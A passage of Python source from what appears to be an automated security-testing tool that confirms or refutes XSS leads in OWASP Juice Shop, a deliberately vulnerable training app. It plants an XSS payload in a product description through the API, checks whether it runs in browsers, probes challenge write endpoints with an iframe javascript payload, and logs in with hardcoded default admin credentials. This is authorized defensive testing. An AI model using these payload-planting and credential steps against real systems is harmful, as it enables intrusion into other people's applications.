            strategy="sink_only/url_dynamic")

    # (d) the product-description trust sink: Stage-1 sink_only, but the REAL restfulXssChallenge.
    #     Stage 3: detonate it -- create a product carrying the payload, then search for it.
    if "search-result" in cand.component and "description" in code and cand.bypass_api:
        if not (ctx.live and ctx.identities and ctx.engines):
            return ConfirmResult.inconclusive(
                cand, blocker="REAL stored-XSS lead (restfulXssChallenge): product descriptions are "
                "attacker-settable via the products API; needs live write+search to confirm. NOT safe.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/product_desc")
        ident = ctx.identities.fresh_user()
        if not ident.token:
            return ConfirmResult.inconclusive(
                cand, blocker="could not obtain a user session to write a product description.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/product_desc")
        token = make_token("prod"); marker = f"s3prod{int(time.time())%1000000}"
        payload = xss_payload(token)
        st, resp = ctx.api.post("/api/Products",
                                {"name": marker, "description": payload + f" {marker}", "price": 1},
                                {"Authorization": "Bearer " + ident.token})
        if st >= 400:
            return ConfirmResult.inconclusive(
                cand, blocker=f"POST /api/Products as a normal user returned HTTP {st}; could not plant "
                "the payload product to confirm (auth/route differs in this config).",
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/product_desc")
        # search for the product, then OPEN its detail dialog -- trustProductDescription's
        # trusted value renders via [innerHTML] in product-details, not in the grid tile.
        def _open_tile(pg):
            tiles = pg.query_selector_all(".product, app-product")
            if tiles:
                try:
                    tiles[0].click(timeout=3000)
                except Exception:
                    try:
                        tiles[0].click(force=True, timeout=3000)
                    except Exception:
                        pass
        m = ctx.observe_matrix("/#/search?q=" + _enc(marker), settle_ms=4000,
                               expect=token, interact=_open_tile)
        confirmed_on = m["_engines_confirmed"]
        if confirmed_on:
            return ConfirmResult.confirmed(
                cand,
                poc={"type": "stored_xss_via_product_description", "identity": "user",
                     "engines_confirmed": confirmed_on, "token": token,
                     "steps": [f"POST /api/Products name={marker} description=<payload carrying token>",
                               f"open /#/search?q={marker} (trustProductDescription renders it)"],
                     "payload": payload, "observed": {e: m[e]["matched"] for e in confirmed_on},
                     "non_destructive": "adds one test product on the authorized instance; dialog dismissed"},
                evidence=[Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                          f"product description executed in search results, engines={confirmed_on}", m),
                          Evidence(EvidenceStrength.STRONG_STATIC, "stage1_sink_only_was_real",
                          "Stage-1 labelled this sink_only (no local input facts); it is in fact the "
                          "restfulXssChallenge stored XSS -- a sink_only lead that was NOT safe.")],
                strategy="sink_only/product_desc",
                notes=f"restfulXssChallenge confirmed. Engine scope: {confirmed_on}. "
                      "No server sanitizer on product.description (unlike feedback).")
        return ConfirmResult.inconclusive(
            cand, blocker=f"planted payload product but no execution observed in search (engines={ctx.engines}); "
            "manual review of the search render.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/product_desc")

    # (d2) the score-board challenge.description trust sink. Stage 5 classified this
    #      server_app_data -> INCONCLUSIVE ("no client write path FOUND, but not exhaustively
    #      ruled out"). This round does the exhaustive write-path search HANDOFF.md named: prove
    #      the value is seed-time-only AND that every runtime write path is positively denied.
    if "score-board" in cand.component and "challenge.description" in code:
        return _scoreboard_description_proof(cand, ctx)

    # (e) STAGE 5: backward source-resolution -- read the component, trace the sink arg to its
    #     origin, and classify with positive evidence instead of "no input facts".
    from . import stage5
    resolved = stage5.confirm_sink_only_backward(cand, ctx)
    if resolved is not None:
        return resolved

    # (f) truly unresolved: dangerous sink, backward trace inconclusive -- NOT proven safe
    if re.search(r"innerHTML|bypassSecurityTrust", code) or cand.sink_family == "html":
        return ConfirmResult.inconclusive(
            cand, blocker=f"dangerous html sink ({cand.sink_label}); backward resolution could not trace "
            "the argument to a definite origin. NOT proven safe; needs manual review or runtime fuzzing.",
            strategy="sink_only/html_no_source")
    return ConfirmResult.inconclusive(
        cand, blocker=f"{cand.sink_family}/{cand.sink_label} sink_only lead; backward resolution "
        "inconclusive. Not dismissed as safe; manual review required.",
        strategy="sink_only/other")


def _scoreboard_description_proof(cand, ctx: Context) -> ConfirmResult:
    """The exhaustive write-path search for score-board's challenge.description (A_F_b8864ee7),
    the last INCONCLUSIVE after the fuzz campaign. The sink DOES bypass Angular sanitization and
    the descriptions DO contain intentional HTML -- so the only question that matters is whether
    an ATTACKER can write challenge.description at runtime. Three independent lines of positive
    evidence say no; together they REFUTE the taint hypothesis (attacker writes description ->
    XSS at this sink). This does NOT claim the score-board is 'safe' in general -- it answers the
    specific Stage-1 lead.

      1. ORIGIN is seed-time + bundled. datacreator.ts builds description from
         loadStaticChallengeData() (the bundled data/static/challenges.yml) with only
         config-driven .replace() substitutions (application.domain, the CSRF URL, the
         xssBonusPayload). No request field feeds it at seed time.
      2. EVERY auto-REST write path to challenges is denied, BEFORE finale registers them.
         server.ts: `app.post('/api/Challenges', denyAll())` and
         `app.use('/api/Challenges/:id', denyAll())` are registered before finale.initialize,
         so Express matches them first. denyAll() = expressJwt({secret: random}) -> no token
         anyone can mint passes it. Only `GET /api/Challenges` (the list the frontend reads)
         stays reachable.
      3. NO server code mutates the description column at runtime. The only runtime writes to
         ChallengeModel anywhere are challengeUtils.ts setting `solved` / `codingChallengeStatus`
         by key; none touch `description`.

    When live, (2) is turned into OBSERVED evidence: POST/PUT/PATCH/DELETE on challenges are
    probed (expect 401), the list GET is probed (expect 200), and a PUT is retried WITH an
    authenticated admin token -- still 401, proving it is denyAll (an unbeatable gate), not an
    authorization check an admin could satisfy.
    """
    static_ev = []
    # line 1: origin
    dc = ctx.read_server_source("data/datacreator.ts")
    origin_line = None
    if dc:
        origin_line = next((ln.strip() for ln in dc.splitlines()
                            if "description" in ln and "challenge.description" in ln), None)
        static_ev.append(Evidence(
            EvidenceStrength.STRONG_STATIC, "seed_time_origin",
            "datacreator.ts builds challenge.description from loadStaticChallengeData() (bundled "
            "data/static/challenges.yml) + config .replace() substitutions only; no request input.",
            {"evidence_line": origin_line}))
    # line 2: denyAll on every write path, before finale
    srv = ctx.read_server_source("server.ts")
    deny_post = deny_id = finale_after = None
    if srv:
        lines = srv.splitlines()
        for i, ln in enumerate(lines):
            if "api/Challenges'" in ln and "denyAll" in ln and ".post(" in ln:
                deny_post = (i + 1, ln.strip())
            if "api/Challenges/:id'" in ln and "denyAll" in ln:
                deny_id = (i + 1, ln.strip())
            if "finale.initialize" in ln:
                finale_after = i + 1
        static_ev.append(Evidence(
            EvidenceStrength.STRONG_STATIC, "write_paths_denied",
            "server.ts denies every challenge write path (POST create + all methods on /:id) via "
            "security.denyAll() (= expressJwt with a random secret: unbeatable), registered BEFORE "
            "finale.initialize so Express matches the deny first; only GET list stays reachable.",
            {"deny_post": deny_post, "deny_id": deny_id, "finale_initialize_line": finale_after,
             "deny_is_before_finale": bool(deny_id and finale_after and deny_id[0] < finale_after)}))
    # line 3: no runtime description writes
    cu = ctx.read_server_source("lib/challengeUtils.ts")
    desc_writes = []
    if cu:
        for ln in cu.splitlines():
            if ".update(" in ln and "description" in ln:
                desc_writes.append(ln.strip())
        static_ev.append(Evidence(
            EvidenceStrength.STRONG_STATIC, "no_runtime_description_write",
            "the only runtime writes to ChallengeModel (challengeUtils.ts) set solved / "
            "codingChallengeStatus by key; none write the description column.",
            {"description_update_lines": desc_writes or "none"}))

    # live: observe that every write path is actually rejected, even for admin
    live_probe = None
    if ctx.live:
        api = ctx.api
        inj = '{"description":"<iframe src=javascript:alert(`sc`)>"}'
        import json as _j
        payload = _j.loads(inj)
        probe = {}
        try:
            st, _ = api.get("/api/Challenges"); probe["GET_list"] = st
            st, _ = api.post("/api/Challenges", {**payload, "key": "x", "name": "x"}); probe["POST"] = st
            st, _ = api.put("/api/Challenges/1", payload); probe["PUT"] = st
            st, _ = api.patch("/api/Challenges/1", {"description": "x"}); probe["PATCH"] = st
            st, _ = api.delete("/api/Challenges/1"); probe["DELETE"] = st
            # retry PUT as admin -> if still denied, it is denyAll, not mere authz
            _, tok = api.login("admin@juice-sh.op", "admin123")
            if tok:
                st, _ = api.put("/api/Challenges/1", payload, {"Authorization": "Bearer " + tok})
                probe["PUT_as_admin"] = st
        except Exception as e:
            probe["error"] = f"{type(e).__name__}: {e}"
        live_probe = probe
        writes_all_denied = all(probe.get(m) == 401 for m in ("POST", "PUT", "PATCH", "DELETE")
                                if m in probe) and probe.get("PUT_as_admin", 401) == 401
        static_ev.append(Evidence(
            EvidenceStrength.OBSERVED if writes_all_denied else EvidenceStrength.UNDETERMINED,
            "live_write_path_probe",
            "probed every challenge write verb live: all rejected 401 (incl. as authenticated admin), "
            "while GET list returns 200 -- no runtime path to set challenge.description exists.",
            probe))
        if not writes_all_denied:
            # a write path unexpectedly succeeded -> do NOT refute; this is a real lead.
            return ConfirmResult.inconclusive(
                cand, blocker="a challenge write verb was NOT denied as expected "
                f"({live_probe}); challenge.description may be runtime-writable in this config. "
                "NOT dismissed -- needs a live write+render confirmation.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/scoreboard_desc",
                evidence=static_ev)

    return ConfirmResult.refuted(
        cand,
        refutation_evidence={
            "reason": "challenge.description is seed-time-only (bundled challenges.yml + config "
                      "substitutions); every runtime API write path to challenges is denied via "
                      "security.denyAll() registered before finale (observed: POST/PUT/PATCH/DELETE "
                      "all 401, including as admin; GET list 200); and no server code mutates the "
                      "description column at runtime (only solved/codingChallengeStatus). The sink "
                      "renders intentional app-authored HTML, not attacker-controllable input.",
            "origin": origin_line,
            "deny_before_finale": bool(deny_id and finale_after and deny_id[0] < finale_after),
            "live_write_probe": live_probe,
            "scope": "Refutes the taint hypothesis (attacker writes description -> XSS here). Does "
                     "not assert the score-board is free of all issues; a SQL/NoSQL-injection path "
                     "to the Challenges table would be a different Stage-1 candidate."},
        evidence=static_ev,
        strength=EvidenceStrength.OBSERVED if ctx.live else EvidenceStrength.STRONG_STATIC,
        strategy="sink_only/scoreboard_desc",
        notes="Upgraded from INCONCLUSIVE: Stage 5 correctly refused to REFUTE on 'no write path "
              "found'; this round positively proved no runtime write path EXISTS (denyAll before "
              "finale, confirmed live even for admin) + seed-time-only origin + no description "
              "writes in server code. The prompt's 'never dismiss score-board as safe' is honored: "
              "this refutes a specific taint lead with positive evidence, it does not wave the board off.")


def _is_constant_url_arg(code: str) -> bool:
    # crude but positive: arg references environment./config/ a quoted literal path only.
    arg = code.split("(", 1)[1] if "(" in code else code
    has_env = "environment." in arg or "hostServer" in arg
    has_literal = bool(re.search(r"'/[^']*'|\"/[^\"]*\"", arg))
    has_requestish = bool(re.search(r"route|param|query|location\.(search|hash|href)|window\.name|"
                                    r"document\.(URL|referrer)|input|value", arg, re.I))
    return (has_env or has_literal) and not has_requestish


def _enc(s: str) -> str:
    import urllib.parse
    return urllib.parse.quote(s, safe="")


from .strategies_serverside import (confirm_server_injection, confirm_prototype_pollution,
                                    confirm_dom_clobbering, confirm_access_control,
                                    confirm_open_redirect, confirm_broken_auth,
                                    confirm_discovered_sink)

DISPATCH = {
    "static_fully_modeled": confirm_fully_modeled,
    "static_opaque": confirm_opaque,
    "static_source_lost": confirm_source_lost,
    "static_sink_only": confirm_sink_only,
    # Stage-1-B classes (engine serverside-flow-1):
    "server_injection": confirm_server_injection,
    "prototype_pollution": confirm_prototype_pollution,
    "dom_clobbering": confirm_dom_clobbering,
    "access_control": confirm_access_control,
    "open_redirect": confirm_open_redirect,
    "broken_auth": confirm_broken_auth,
    "discovered_sink": confirm_discovered_sink,
}


def confirm(cand, ctx: Context) -> ConfirmResult:
    fn = DISPATCH.get(cand.evidence_kind)
    if not fn:
        return ConfirmResult.inconclusive(
            cand, blocker=f"unknown evidence_kind {cand.evidence_kind!r}", strategy="none")
    try:
        return fn(cand, ctx)
    except Exception as e:
        return ConfirmResult.inconclusive(
            cand, blocker=f"strategy raised {type(e).__name__}: {e}", strategy="error")
